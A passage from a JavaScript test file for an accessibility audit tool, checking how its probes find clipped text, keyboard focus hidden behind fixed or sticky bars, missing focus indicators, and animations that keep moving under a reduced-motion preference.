      #lines { width: 380px; height: 40px } #letters { width: 162px } #words { letter-spacing: 0.12em; width: 340px; height: 24px } #paragraphs { height: 56px }`,
    );
    expect(facts.clipped.map((b) => [b.selector, b.shortened, b.cutBefore])).toEqual(['#lines', '#letters', '#words', '#paragraphs'].map((id) => [id, false, false]));
  }, 60_000);

  it('looks at the box that does the cutting', async () => {
    const facts = await spacingOf(
      // The box that clips is not the container of the text in it.
      '<div class="label"><span class="out">Total due</span></div>'
      // The inner box grows with its text; the outer one does not.
      + '<div class="label" id="outer"><div class="inner"><p>Total due</p></div></div>'
      // The span around the text has no box of its own.
      + '<div class="label" id="boxless"><span class="contents">Total due</span></div>'
      // A strip that cuts its other items off without the spacing too, as a slider does.
      + '<div class="label strip" id="strip"><span>Total due</span> <span>Next item</span></div>',
      `${LABEL} p { margin: 0 } .out { position: absolute; width: 96px } .inner { overflow: hidden } .contents { display: contents } .strip { white-space: nowrap }`,
    );
    expect(facts.clipped.map((b) => [b.selector, b.text, b.shortened, b.cutBefore])).toEqual([
      ['#outer', 'Total due', false, false], ['#boxless', 'Total due', false, false], ['#strip', 'Total due', false, true],
    ]);
  }, 60_000);

  it('counts text pushed off a screen whose overflow is hidden', async () => {
    const row = `<p class="row">${'Menu '.repeat(8).trim()}</p>`;
    const css = `body { margin: 0; ${MONO} } .row { white-space: nowrap }`;
    expect(await spacingOf(row, css)).toEqual({ clipped: [] });
    expect((await spacingOf(row, `${css} body { overflow-x: hidden }`)).clipped).toMatchObject([{ selector: 'body', shortened: false, cutBefore: false }]);
  }, 60_000);

  it('works under a CSP without inline styles, and leaves the viewport and the adopted sheets as they were', async () => {
    await open('<p class="label" id="cut">Total due</p>', LABEL, { headers: { 'content-security-policy': "style-src 'self'" } });
    await page.evaluate(() => {
      window.own = new CSSStyleSheet();
      window.own.replaceSync('p { color: teal }');
      document.adoptedStyleSheets = [window.own];
    });
    const state = () => page.evaluate(() => {
      const { color, letterSpacing, lineHeight } = getComputedStyle(document.getElementById('cut'));
      return { width: innerWidth, height: innerHeight, sheets: document.adoptedStyleSheets.length, own: document.adoptedStyleSheets[0] === window.own, color, letterSpacing, lineHeight };
    });
    const before = await state();
    expect(before).toEqual({ width: 412, height: 839, sheets: 1, own: true, color: 'rgb(0, 128, 128)', letterSpacing: 'normal', lineHeight: '20px' });
    expect(selectors((await probeTextSpacing(page)).clipped)).toEqual(['#cut']);
    expect((await probeReflow(page)).scrollWidth).toBe(320);
    expect(page.viewportSize()).toEqual({ width: 412, height: 839 });
    expect(await state()).toEqual(before);
  }, 60_000);

  it('starts no probe in a document that is still loading, and answers nothing in one it has not started in', async () => {
    await open('<script>window.early = [__atelierLayout.start(), __atelierKeyboard.start()];</script>');
    const answers = await page.evaluate(async () => {
      const [layout, keyboard] = [window.__atelierLayout, window.__atelierKeyboard];
      const calls = [layout.overflow, layout.reflow, layout.spacing, keyboard.visit, keyboard.results];
      return [...window.early, ...await Promise.all(calls.map((call) => call())), layout.start(), keyboard.start()];
    });
    expect(answers).toEqual([...Array(7).fill(null), true, true]);
  }, 60_000);

  it('reads data-atelier-ignore when it finds the element, whatever the page has made of its classes by then', async () => {
    const mark = `<main data-atelier-ignore="${REFLOW}"><p class="label" data-atelier-ignore>Total due</p></main>`;
    const rename = '<script>const p = document.querySelector("p"); addEventListener("resize", () => { p.className = "narrow label"; });</script>';
    const marks = { ignore: ['', REFLOW] };
    expect((await spacingOf(mark, LABEL)).clipped).toMatchObject([{ selector: 'body > main > p.label', ...marks }]);
    expect((await reflowOf(`${mark}${rename}`, `${LABEL} p.label { width: 600px }`)).offenders).toMatchObject([{ selector: 'body > main > p.narrow.label', ...marks }]);

    // The target of an event too, and out of a shadow tree.
    await open(`<div id="host" data-atelier-ignore="inp-estimate-over-budget"></div><script>
      document.getElementById("host").attachShadow({ mode: "open" }).innerHTML = "<p data-atelier-ignore='loaf-long-script'><button>Go</button></p>";
      document.getElementById("host").shadowRoot.querySelector("button").onclick = () => { const end = performance.now() + 60; while (performance.now() < end); };</script>`);
    await page.getByRole('button').click();
    await page.waitForFunction(() => window.__atelierUx.events.some((e) => e.name === 'click'));
    expect(await page.evaluate(() => window.__atelierIgnores(document.getElementById('host').shadowRoot.querySelector('button')))).toEqual(['loaf-long-script', 'inp-estimate-over-budget']);
    const click = cleanEntries(await page.evaluate(() => window.__atelierUx.events)).find((e) => e.name === 'click');
    expect(click).toMatchObject({ target: '#host', ignore: ['inp-estimate-over-budget'] });
  }, 60_000);

  it('reaches the report through the whole audit, except where data-atelier-ignore says not to', async () => {
    const audit = (url) => auditRuntimeUx({
      url, dynamic: true, areas: ['mobile'], write: false, brand: null, timestamp: FIXED_TS,
      dynamicLimits: { settleMs: 100, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 },
    });
    const res = await audit(join(DYNAMIC_FIXTURES, 'layout', 'index.html'));
    expect(res.raw.errors).toEqual([]);
    expect(outcome(res, REFLOW)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#plans'] });
    expect(outcome(res, SPACING)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#total'] });
    expect(outcome(res, 'tap-target-under-minimum')).toEqual({ status: 'failed', suppressed: 2, nodes: ['#back', '#forward'] });
    expect(res.pass).toBe(false);

    for (const path of [join(REPO_ROOT, 'plugins', 'atelier', 'examples', 'page.html'), join(FIXTURES_DIR, 'e2e', 'clean', 'index.html')]) {
      const clean = await audit(path);
      expect(clean.raw.errors, path).toEqual([]);
      for (const id of [REFLOW, SPACING]) expect(outcome(clean, id), `${id} on ${path}`).toMatchObject({ status: 'passed', nodes: [] });
      expect(clean.raw.incomplete, path).toEqual([]);
    }
  }, 120_000);

  describe('keyboard focus', () => {
    const OBSCURED = 'focus-obscured-by-fixed-element';
    const INDICATOR = 'no-visible-focus-indicator';
    const walkOf = async (...args) => {
      await open(...args);
      return probeKeyboard(page, 40);
    };
    const links = (n) => Array.from({ length: n }, (_, i) => `<p><a href="#x">Link ${i + 1}</a></p>`).join('');

    // The screen is 839 px high. The bar covers the last 80 px and the link in them, and as the link is on screen already, focus does not scroll to it.
    const LINK = '<div style="height: 780px"></div><a id="link" href="#x">Link</a><div style="height: 900px"></div>';
    const BASE = 'body { margin: 0 } #link { display: block; height: 40px }';
    const BAR = `${BASE} #bar { position: fixed; left: 0; right: 0; bottom: 0; height: 80px; background: #fff }`;

    it('names the link that a fixed bar hides and the bar, and passes once scroll-padding keeps the link clear', async () => {
      const facts = await walkOf(`${LINK}<div id="bar">Cookies</div>`, BAR);
      expect(facts).toEqual({ stops: 1, obscured: [{ selector: '#link', tag: 'a', text: 'Link', coveredBy: '#bar', opaque: true }], noIndicator: [] });
      const r = await judge(OBSCURED, { keyboard: facts });
      expect(r).toMatchObject({ status: 'failed', incomplete: [], nodes: [{ selector: '#link', data: { coveredBy: '#bar' } }] });
      expect(r.nodes[0].message).toContain('hidden behind #bar');

      const clear = await walkOf(`${LINK}<div id="bar">Cookies</div>`, `${BAR} html { scroll-padding-bottom: 80px }`);
      expect(clear).toEqual({ stops: 1, obscured: [], noIndicator: [] });
      expect((await judge(OBSCURED, { keyboard: clear })).status).toBe('passed');
    }, 60_000);

    it('finds a link that a sticky header hides on the way back up, the same on a second run, and none with scroll-padding', async () => {
      const body = `<header id="top">Shop</header>${links(30)}`;
      const css = 'html { scroll-behavior: smooth } body { margin: 0 } #top { position: sticky; top: 0; height: 60px; background: #fff } p { margin: 0; height: 40px } a { display: block; height: 20px }';
      const facts = await walkOf(body, css);
      expect(facts).toMatchObject({ stops: 30, noIndicator: [] });
      expect(facts.obscured.length).toBeGreaterThan(0);
      for (const stop of facts.obscured) expect(stop).toMatchObject({ tag: 'a', coveredBy: '#top', opaque: true });
      expect(await walkOf(body, css)).toEqual(facts);
      expect(await walkOf(body, `${css} html { scroll-padding-top: 60px }`)).toEqual({ stops: 30, obscured: [], noIndicator: [] });

      // The marker holds although a script gives the box around each link a class.
      const reveal = '<script>addEventListener("focusin", (e) => e.target.parentElement.classList.add("is-visible"));</script>';
      const marked = await walkOf(`${body.replaceAll('<a ', `<a data-atelier-ignore="${OBSCURED}" `)}${reveal}`, css);
      expect(marked.obscured[0].selector).toMatch(/p\.is-visible/);
      expect(await judge(OBSCURED, { keyboard: marked })).toMatchObject({ status: 'passed', suppressed: facts.obscured.length });
    }, 60_000);

    it('passes a link that shows in part or through a transparent layer, and asks for review behind a see-through one', async () => {
      const gif = 'data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==';
      const frame = (style) => `<iframe title="Chat" srcdoc="Chat" style="${style}"></iframe>`;
      let half;
      for (const [style, opaque, content = 'Cookies'] of [
        ['height: 40px', null],
        ['background: none', null],
        ['opacity: 0', null],
        ['background: linear-gradient(transparent, #fff)', false],
        [`background: url(${gif})`, false],
        ['opacity: 0.5', false],
        ['background: rgb(255 255 255 / 0.5)', false],
        ['background: rgb(255 255 255 / 0.9)', true],
        ['background: linear-gradient(gold, #fff)', true],
        // No script can tell whether a picture or a frame is see-through.
        ['background: none', false, `<img src="${gif}" alt="">`],
        ['background: none', false, '<canvas></canvas>'],
        ['background: none', false, '<video></video>'],
        ['background: none', false, frame('')],
        ['background: none', true, frame('background: #fff')],
      ]) {
        const facts = await walkOf(`${LINK}<div id="bar">${content}</div>`, `${BAR} #bar { ${style} } #bar > * { display: block; width: 100%; height: 100%; border: 0 }`);
        expect(facts.obscured.map((o) => [o.selector, o.coveredBy, o.opaque]), `${style}, ${content}`).toEqual(opaque === null ? [] : [['#link', '#bar', opaque]]);
        if (style.includes('/ 0.5')) half = facts;
      }
      expect(await judge(OBSCURED, { keyboard: half })).toMatchObject({ status: 'incomplete', nodes: [], incomplete: [{ selector: '#link' }] });
      const res = await auditRuntimeUx({
        url: page.url(), dynamic: true, dynamicImpl: async () => ({ ...emptyFacts(), keyboard: half }), areas: ['panels'], write: false, brand: null, timestamp: FIXED_TS,
      });
      expect(res.raw.incomplete.map((v) => v.ruleId)).toEqual([`atelier/runtime-ux/${OBSCURED}`]);
      expect(res.pass).toBe(true);
    }, 60_000);

    it('finds a cover in a shadow root, and looks at what a link holds as well as at its own box', async () => {
      const icon = '<svg width="24" height="24"><rect width="24" height="24"/></svg>';
      const bar = '<div id="bar">Cookies</div>';
      for (const [body, css, expected] of [
        // The host gives the cover its name.
        [`${LINK}<x-bar id="host"></x-bar><script>document.getElementById("host").attachShadow({ mode: "open" }).innerHTML`
          + ' = "<div style=\'position: fixed; left: 0; right: 0; bottom: 0; height: 80px; background: #fff\'>Cookies</div>";</script>', BASE, [['#link', '#host']]],
        // The box of a link around an icon can have no height, and the box of one around a tall picture is only a line of text high.
        [`<div style="height: 780px"></div><a id="icon" href="#x">${icon}</a>${bar}`, `${BAR} #icon { font-size: 0; line-height: 0 }`, [['#icon', '#bar']]],
        [`<div style="height: 600px"></div><a id="tall" href="#x"><svg width="24" height="220"><rect width="24" height="220"/></svg></a>${bar}`, BAR, []],
        [`<div style="height: 900px"></div><div id="bar"><a id="in" href="#x">In the bar</a></div>`, BAR, []],
      ]) {
        const facts = await walkOf(body, css);
        expect(facts.stops, body).toBe(1);
        expect(facts.obscured.map((o) => [o.selector, o.coveredBy]), body).toEqual(expected);
      }
    }, 60_000);

    it('lists each control in an open shadow root, although they share the selector of its host', async () => {
      const facts = await walkOf('<x-tools id="tools"></x-tools><script>document.getElementById("tools").attachShadow({ mode: "open" }).innerHTML'
        + ' = "<style>button:focus { outline: none }</style><button>Save</button> <button>Delete</button>";</script>');
      expect(facts).toMatchObject({ stops: 2, obscured: [] });
      const r = await judge(INDICATOR, { keyboard: facts });
      expect(r.nodes.map((n) => [n.selector, n.snippet])).toEqual([['#tools', 'button "Save"'], ['#tools', 'button "Delete"']]);
    }, 60_000);

    it('flags a button whose focus shows nowhere, and none of the usual ways to show it', async () => {
      const buttons = ['plain', 'clear', 'empty', 'hand', 'outline', 'ring', 'fill', 'after', 'late'];
      const facts = await walkOf(
        buttons.map((id) => `<p><button id="${id}">Save</button></p>`).join('')
        + '<div class="group"><button id="inside">Save</button></div><p><input type="checkbox" id="check"><label for="check">News</label></p>',
        `*:focus { outline: none }
        #clear:focus { outline: 3px solid transparent } #empty:focus { box-shadow: 0 0 0 0 blue, 0 0 #0000 } #hand:focus { cursor: help }
        #outline:focus-visible { outline: 2px solid blue } #ring:focus { box-shadow: 0 0 0 3px blue } #fill:focus { background: gold }
        #after:focus::after { content: ""; position: absolute; border: 1px solid blue }
        #late { transition: box-shadow 2s 5s } #late:focus { box-shadow: 0 0 0 3px blue }
        .group:focus-within { background: gold } #check:focus + label { color: red }`,
        // The transitions are stopped under a CSP without inline styles too.
        { headers: { 'content-security-policy': "style-src 'self'" } },
      );
      expect(facts).toMatchObject({ stops: 11, obscured: [] });
      const r = await judge(INDICATOR, { keyboard: facts });
      expect(selectors(r.nodes)).toEqual(['#plain', '#clear', '#empty', '#hand']);
      for (const node of r.nodes) expect(node.message).toMatch(/^Nothing on it or next to it changes/);

      // The ring of the control that gets focus next says nothing about this one.
      const card = await walkOf('<div id="card" tabindex="0">Card <button>Open</button></div>', '#card:focus { outline: none }');
      expect(selectors(card.noIndicator)).toEqual(['#card']);
    }, 60_000);

    it('says so when the control itself is out of sight', async () => {
      const box = (id) => `<p><input type="checkbox" id="${id}"> <span>Box</span></p>`;
      const facts = await walkOf(
        `<a id="skip" href="#x">Skip</a><nav id="menu"><a id="home" href="#x">Home</a></nav>${box('news')}${box('sale')}<p><a href="#x">Link</a></p>`,
        '#skip { position: absolute; top: -40px } #skip:focus { top: 0 } #menu { position: fixed; top: 0; right: 0; width: 200px; transform: translateX(100%) }'
        + 'input { position: absolute; opacity: 0 } #sale:focus + span { outline: 2px solid blue }',
      );
      expect(facts).toMatchObject({ stops: 5, obscured: [] });
      const r = await judge(INDICATOR, { keyboard: facts });
      expect(selectors(r.nodes)).toEqual(['#home', '#news']);
      for (const node of r.nodes) expect(node.message).toMatch(/^It cannot be seen when it gets keyboard focus/);
    }, 60_000);

    it('counts a control that a page hides from view as out of sight, and not as hidden behind the header it scrolls under', async () => {
      const css = 'body { margin: 0 } #top { position: sticky; top: 0; height: 60px; background: #fff } p { margin: 0; height: 83px } '
        + '.gone { position: absolute; width: 1px; height: 1px; overflow: hidden; padding: 0; border: 0 } .cut { width: 2px; height: 2px; overflow: hidden } '
        + '.check { position: absolute; clip: rect(0 0 0 0); pointer-events: none }';
      for (const control of [
        '<button class="gone">Copy</button>', '<button class="gone"><span>Copy</span></button>',
        '<button class="gone"><svg width="24" height="24" style="pointer-events: none"><rect width="24" height="24"/></svg></button>',
        // Itself as large as ever, with a pixel left of it.
        '<div class="cut"><input type="file"></div>',
        '<input type="checkbox" class="check">',
      ]) {
        const facts = await walkOf(`<header id="top">Shop</header>${`<p>${control}</p>`.repeat(15)}`, css);
        expect(facts, control).toMatchObject({ stops: 15, obscured: [] });
        expect(facts.noIndicator.map((stop) => stop.seen), control).toEqual(Array(15).fill(false));
      }

      // Not these: round, turned, clicked through, in an svg, or in part in a box that cuts off the rest.
      const seen = await walkOf(
        '<button class="round">1</button><button class="turned">2</button><button class="through">3</button>'
        + '<svg width="50" height="50"><a href="#x"><circle cx="25" cy="25" r="20" fill="none" stroke="#000"/></a></svg>'
        + '<div class="strip"><button class="round">4</button></div>',
        '*:focus { outline: none } button { display: block; margin: 20px; width: 60px; height: 60px } .round { border-radius: 50% } .turned { transform: rotate(45deg) } '
        + '.through { pointer-events: none } .strip { overflow: clip; width: 40px }',
      );
      expect(seen.noIndicator.map((stop) => [stop.tag, stop.text, stop.seen])).toEqual([['button', '1', true], ['button', '2', true], ['button', '3', true], ['a', '', true], ['button', '4', true]]);
    }, 60_000);

    it('looks at all of a page that is wider than the screen, which moves along with focus', async () => {
      const facts = await walkOf(`<table><tr>${'<td><a href="#x">Column</a></td>'.repeat(12)}</tr></table>`, 'td { padding: 0 20px } a:focus { outline: 3px solid red }');
      expect(facts).toEqual({ stops: 12, obscured: [], noIndicator: [] });
    }, 60_000);

    it('does not judge controls that show focus themselves, that no script can look into or that have nothing to see', async () => {
      const facts = await walkOf(
        '<p><input id="name"></p><p><textarea></textarea></p><p><input type="date"></p><p><input type="range"></p><div contenteditable>Text</div>'
        + '<p><iframe title="Map" srcdoc="<a href=\'#x\'>One</a> <a href=\'#x\'>Two</a>"></iframe></p><p><x-field tabindex="0"></x-field></p>'
        + '<p><a href="#x"></a></p><p><span tabindex="0" aria-hidden="true">End of a focus trap</span></p>'
        + '<script>document.querySelector("x-field").attachShadow({ mode: "closed" }).innerHTML = "<b>Field</b>";</script>',
        '*:focus { outline: none }',
      );
      expect(facts).toEqual({ stops: 9, obscured: [], noIndicator: [] });
    }, 60_000);

    it('ends the same way every time, and does nothing on a page without controls', async () => {
      // Focus leaves the page at the end of each walk. The browser window, which gets it, hands it straight back every few times.
      const runs = [];
      for (let i = 0; i < 6; i++) {
        await open(links(5));
        runs.push(await probeKeyboard(page, 3));
      }
      expect(runs[0]).toMatchObject({ obscured: [], noIndicator: [] });
      expect(runs).toEqual(Array(6).fill(runs[0]));

      const none = await walkOf('<p>Text</p>');
      expect(none).toEqual({ stops: 0, obscured: [], noIndicator: [] });
      for (const id of [OBSCURED, INDICATOR]) expect((await judge(id, { keyboard: none })).status, id).toBe('notApplicable');
    }, 60_000);

    it('reaches the report through the whole audit, except where data-atelier-ignore says not to', async () => {
      const audit = (url) => auditRuntimeUx({
        url, dynamic: true, areas: ['panels'], write: false, brand: null, timestamp: FIXED_TS,
        dynamicLimits: { settleMs: 100, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 },
      });
      const found = await audit(join(DYNAMIC_FIXTURES, 'keyboard', 'index.html'));
      expect(found.raw.errors).toEqual([]);
      expect(outcome(found, OBSCURED)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#terms'] });
      expect(outcome(found, INDICATOR)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#save'] });
      expect(found.pass).toBe(false);

      // Two pages with nothing to find, the second one with a fixed bar at the bottom.
      for (const path of [join(REPO_ROOT, 'plugins', 'atelier', 'examples', 'page.html'), join(FIXTURES_DIR, 'e2e', 'clean', 'index.html')]) {
        const clean = await audit(path);
        expect(clean.raw.errors, path).toEqual([]);
        for (const id of [OBSCURED, INDICATOR]) expect(outcome(clean, id), `${id} on ${path}`).toMatchObject({ status: 'passed', nodes: [] });
        expect(clean.raw.incomplete.map((v) => v.ruleId), path).not.toContain(`atelier/runtime-ux/${OBSCURED}`);
      }
    }, 120_000);
  });

  describe('reduced motion', () => {
    const PERSISTS = 'motion-persists-under-reduced-motion';
    const FLOAT = '@keyframes float { to { transform: translateY(-20px) } } .float { animation: float 3s ease-in-out infinite alternate }';
    const TURN = '@keyframes turn { to { transform: rotate(1turn) } } .turn { animation: turn 1s linear infinite }';
    const reduced = (css) => `@media (prefers-reduced-motion: reduce) { ${css} }`;
    /** What still moves on a page. No machine is slow enough for the limit. */
    const motionOf = async (...args) => {
      serve(...args);
      const errors = [];
      const facts = await probeMotion(page, address(), { limits: { motionTimeoutMs: 60_000 }, errors });
      expect(errors).toEqual([]);
      return facts;
    };
    const moversOf = async (...args) => selectors((await motionOf(...args)).animations);

    it('names a hero that never stops floating, and passes it under each of the usual overrides', async () => {
      const hero = '<h1 class="float" id="hero">Shop</h1>';
      const facts = await motionOf(hero, FLOAT);
      expect(facts).toEqual({ animations: [{ selector: '#hero', pseudoElement: null, kind: 'animation', name: 'float', durationMs: 3000, infinite: true }] });
      const r = await judge(PERSISTS, { motion: facts });
      expect(r).toMatchObject({
        status: 'failed', incomplete: [],
        nodes: [{ selector: '#hero', snippet: 'animation: float 3000ms infinite', data: { durationMs: 3000, infinite: true, name: 'float' } }],
      });
      expect(r.nodes[0].message).toContain('animation "float", 3000 ms, endless');

      for (const css of [
        '#hero { animation: none }',
        '* { animation: none !important; transition: none !important }',
        '*, ::before, ::after { animation-duration: 0.01ms !important; animation-iteration-count: 1 !important; transition-duration: 0.01ms !important }',
        '* { animation-duration: 0.01ms !important }',
      ]) {
        const still = await motionOf(hero, `${FLOAT} ${reduced(css)}`);
        expect(still, css).toEqual({ animations: [] });
        expect((await judge(PERSISTS, { motion: still })).status, css).toBe('passed');
      }
    }, 60_000);

    it('judges what an override does, not that there is one', async () => {
      const movers = await moversOf(
        `${['loses', 'moves', 'off', 'paused', 'hidden', 'gone', 'fades', 'late', 'left', 'right', 'opens'].map((id) => `<p class="float" id="${id}">Text</p>`).join('')}
        <div id="clear"><p class="float">Text</p></div><p id="shine">Text</p><p id="opts">Text</p><div style="height: 2000px"></div>
        <script>setTimeout(() => { late.style.visibility = 'visible'; opens.style.left = 0; }, 300);</script>`,
        `${FLOAT} @keyframes fade { to { opacity: 0 } } #shine::after { content: ""; position: absolute; opacity: 0; animation: float 2s infinite }
        #loses { animation: float 2s 9 } #late { visibility: hidden }
        #left, #right, #opens { position: fixed; left: -300px; width: 280px } #right { left: calc(100% + 20px) }
        @media (prefers-reduced-motion: no-preference) { #opts { animation: float 2s infinite } }
        ${reduced(`p { animation: none } #off { animation: none } #paused { animation-play-state: paused } #hidden { visibility: hidden }
          #gone { display: none } #fades { animation-name: fade } #clear { opacity: 0 }`)}`,
      );
      // The override for p loses to a class and to an id. Endless ones come first.
      expect(movers).toEqual(['#moves', '#late', '#opens', '#loses']);
    }, 60_000);

    it('finds what a page reveals on scroll, however late it starts, and no fade or change of color', async () => {
      const facts = await motionOf(
        '<div class="screen">Top</div><p class="reveal up" id="up">Up</p><p class="reveal" id="fade">Fade</p><p class="tint" id="tint">Tint</p>'
          + '<div class="screen"></div><p class="reveal up" id="late">Late</p>'
          + '<script>const io = new IntersectionObserver((all) => all.forEach((e) => e.target.classList.toggle("in", e.isIntersecting)));'
          + 'document.querySelectorAll("p").forEach((p) => io.observe(p));</script>',
        `html { scroll-behavior: smooth } .screen { height: 900px } .reveal { opacity: 0; transition: opacity .6s, transform .6s } .up { transform: translateY(40px) }
        .tint { transition: all .6s } .tint.in { color: red; background: gold } .reveal.in { opacity: 1; transform: none } #late { transition-delay: 3600s }`,
      );
      const up = { selector: '#up', pseudoElement: null, kind: 'transition', name: 'transform', durationMs: 600, infinite: false };
      expect(facts).toEqual({ animations: [up, { ...up, selector: '#late' }] });
    }, 60_000);

    it('finds element.animate(), unless the script asks first, ends it at once or changes nothing', async () => {
      const facts = await motionOf(
        `${['toast', 'slides', 'grows', 'asks', 'ended', 'stuck', 'rests', 'fades'].map((id) => `<p id="${id}">Text</p>`).join('')}<div style="height: 2000px"></div><script>
          const run = (id, frames, options = 800) => document.getElementById(id).animate(frames, options);
          run('toast', { bottom: ['-50px', '0px'] });
          setTimeout(() => document.getElementById('toast').remove(), 300);
          run('slides', { transform: ['translateX(-50px)', 'none'] });
          run('grows', { scale: 1.1 });
          if (!matchMedia('(prefers-reduced-motion: reduce)').matches) run('asks', { transform: ['translateX(-50px)', 'none'] });
          run('ended', { transform: ['translateX(-50px)', 'none'] }, { duration: 800, fill: 'both' }).finish();
          run('stuck', { left: ['0px', '50px'] }, Infinity);
          run('rests', { opacity: [0, 1], transform: 'none' });
          run('fades', { opacity: [0, 1] });
        </script>`,
      );
      const slides = { selector: '#slides', pseudoElement: null, kind: 'script', name: 'transform', durationMs: 800, infinite: false };
      // The toast is gone by the time the page is asked, so it comes last.
      expect(facts).toEqual({ animations: [slides, { ...slides, selector: '#grows', name: 'scale' }, { ...slides, selector: '#toast', name: 'bottom' }] });
    }, 60_000);

    it('does not start a transition itself, between two changes that a script makes before the next frame', async () => {
      const movers = await moversOf(
        `<p id="box">Text</p><script>
          const { style } = document.getElementById('box');
          const twice = () => setTimeout(() => {
            style.transform = 'translateX(90px)';
            requestAnimationFrame(() => { style.transform = 'none'; });
          });
          for (let n = 1; n < 30; n += 1) setTimeout(() => requestAnimationFrame(twice), n * 20);
        </script>`,
        '#box { transition: transform 1s }',
      );
      expect(movers).toEqual([]);
    }, 60_000);

    it('leaves small spinners, busy indicators and scroll-driven animations alone, and nothing else that turns', async () => {
      const facts = await motionOf(
        '<i class="turn ring" id="spinner"></i><svg class="turn" id="icon" width="48" height="48" viewBox="0 0 480 480"><g class="turn" id="part"><path d="M0 0h400v400H0z"/></g></svg>'
          + '<p class="dot" id="dot">Loading</p><div class="turn big" id="progress" role="progressbar" aria-label="Upload"></div>'
          + '<section aria-busy="true"><div class="turn big" id="busy"></div></section><p class="float" id="bar">Read</p><p class="float" id="idle">Text</p>'
          + '<p class="float ring" id="bounces">Text</p><div class="orbit ring" id="orbits"></div><div class="big" id="gear"></div>'
          + '<svg width="200" height="200" viewBox="0 0 50 50"><g class="turn" id="wheel"><path d="M0 0h40v40H0z"/></g></svg>',
        `${FLOAT} ${TURN} .ring { display: block; box-sizing: border-box; width: 64px; height: 64px; border: 4px solid } .big { width: 100px; height: 100px }
        .dot::after, #gear::before { content: ""; position: absolute; width: 20px; height: 20px; animation: turn 1s linear infinite } #gear::before { width: 80px }
        @keyframes orbit { from { transform: rotate(0deg) translateX(90px) rotate(0deg) } to { transform: rotate(1turn) translateX(90px) rotate(-1turn) } } .orbit { animation: orbit 9s infinite }
        #bar { animation: float linear; animation-timeline: scroll() } #idle { animation-timeline: none }`,
      );
      expect(facts.animations.map((a) => [a.selector, a.pseudoElement, a.name])).toEqual([
        ['#bounces', null, 'float'], ['#orbits', null, 'orbit'], ['#gear', '::before', 'turn'], ['#wheel', null, 'turn'],
      ]);
    }, 60_000);

    it('leaves out a turning gradient, and loses nothing else to an element that it cannot look at', async () => {
      const hero = '<p class="float" id="hero">Text</p>';
      const svg = (paint, wheel) => `<svg width="200" height="200"><linearGradient id="paint" ${paint}><stop /></linearGradient><path id="wheel" ${wheel} fill="url(#paint)" d="M0 0h200v200H0z" /></svg>`;
      expect(await moversOf(`${svg('class="turn"', '')}${hero}`, `${FLOAT} ${TURN}`)).toEqual(['#hero']);

      serve(`${svg('', 'class="turn"')}${hero}<script>document.getElementById('wheel').getBBox = () => { throw new Error('no box'); };</script>`, `${FLOAT} ${TURN}`);
      const errors = [];
      const facts = await probeMotion(page, address(), { limits: { motionTimeoutMs: 60_000 }, errors });
      expect(selectors(facts.animations)).toEqual(['#hero']);
      expect(errors).toEqual([{ probe: 'motion', message: 'not every animation could be looked at: no box' }]);
    }, 60_000);

    it('counts each property that moves a box, and neither other properties nor a transform that does nothing', async () => {
      const moves = {
        transform: 'skewX(9deg)', translate: '0 9px', scale: '1.1', rotate: '90deg', 'offset-distance': '9px', 'margin-left': '9px', 'margin-block': '9px',
        top: '9px', right: '9px', bottom: '9px', left: '9px', inset: '9px', 'inset-inline-start': '9px',
      };
      const stays = [
        ['opacity', '.5'], ['color', 'red'], ['filter', 'blur(2px)'], ['background-position', '9px 0'], ['width', '90px'],
        ['transform', 'translate3d(0, 0, 0) scale3d(1, 1, 1) rotate(0deg)'], ['transform', 'matrix(1, 0, 0, 1, 0, 0)'], ['translate', '0 0'], ['scale', '1'], ['rotate', '0deg'],
      ];
      const animate = (id, prop, value, ms = 800) => `@keyframes ${id} { to { ${prop}: ${value} } } #${id} { animation: ${id} ${ms}ms }`;
      const ids = [...Object.keys(moves), ...stays.map((_, i) => `stays-${i}`), 'short', 'longer'];
      const movers = await moversOf(ids.map((id) => `<div id="${id}"></div>`).join(''), [
        "div { position: relative; width: 100px; height: 20px; offset-path: path('M0 0 L90 0'); offset-rotate: 0deg }",
        ...Object.entries(moves).map(([prop, value]) => animate(prop, prop, value)),
        ...stays.map(([prop, value], i) => animate(`stays-${i}`, prop, value)),
        animate('short', 'top', '9px', 100), animate('longer', 'top', '9px', 101),
      ].join('\n'));
      expect(movers).toEqual([...Object.keys(moves), 'longer'].map((id) => `#${id}`));
    }, 60_000);

    it('finds a view transition that moves something, and none once the animation of its pseudo-elements is off', async () => {
      const change = (js) => '<h1>Shop</h1><div id="card">Card</div>'
        + `<script>addEventListener("load", () => document.startViewTransition(() => { document.getElementById("card").${js}; }));</script>`;
      const css = '#card { view-transition-name: card; width: 100px }';
      const moved = await motionOf(change('style.marginTop = "200px"'), css);
      expect(moved.animations).toMatchObject([{ selector: 'html', pseudoElement: '::view-transition-group(card)', kind: 'animation', infinite: false }]);
      expect((await judge(PERSISTS, { motion: moved })).nodes[0].message).toMatch(/^Its ::view-transition-group\(card\) still moves/);

      expect(await motionOf(change('style.marginTop = "200px"'), `${css} ${reduced('::view-transition-group(*) { animation: none }')}`)).toEqual({ animations: [] });
      // Without an override too, when it only fades from one state to the next.
      expect(await motionOf(change('textContent = "Sold"'), css)).toEqual({ animations: [] });
    }, 60_000);

    it('puts the setting of the page back and takes its script out, also when the load fails', async () => {
      const state = async () => {
        await open('<p>Text</p>');
        return page.evaluate(() => [matchMedia('(prefers-reduced-motion: no-preference)').matches, '__atelierMotion' in window]);
      };
      await motionOf('<p>Text</p>');
      expect(await page.evaluate(() => '__atelierMotion' in window)).toBe(true);
      expect(await state()).toEqual([true, false]);
      const missing = probeMotion(page, `${address()}missing`, { limits: { motionTimeoutMs: 60_000 }, errors: [] });
      await expect(missing).rejects.toThrow('the page answered Chromium with HTTP 404, so it was not probed');
      expect(await state()).toEqual([true, false]);
    }, 60_000);

    it('looks at a page that loads itself again when the setting changes', async () => {
      const body = '<p class="float" id="hero">Text</p><script>matchMedia("(prefers-reduced-motion: reduce)").addEventListener("change", () => location.reload());</script>';
      for (const run of [1, 2]) {
        expect(await moversOf(body, FLOAT), `run ${run}`).toEqual(['#hero']);
        // Restoring the preference triggers a reload after the probe returns. Verify it, then
        // leave the document so its listener cannot race the next probe's navigation.
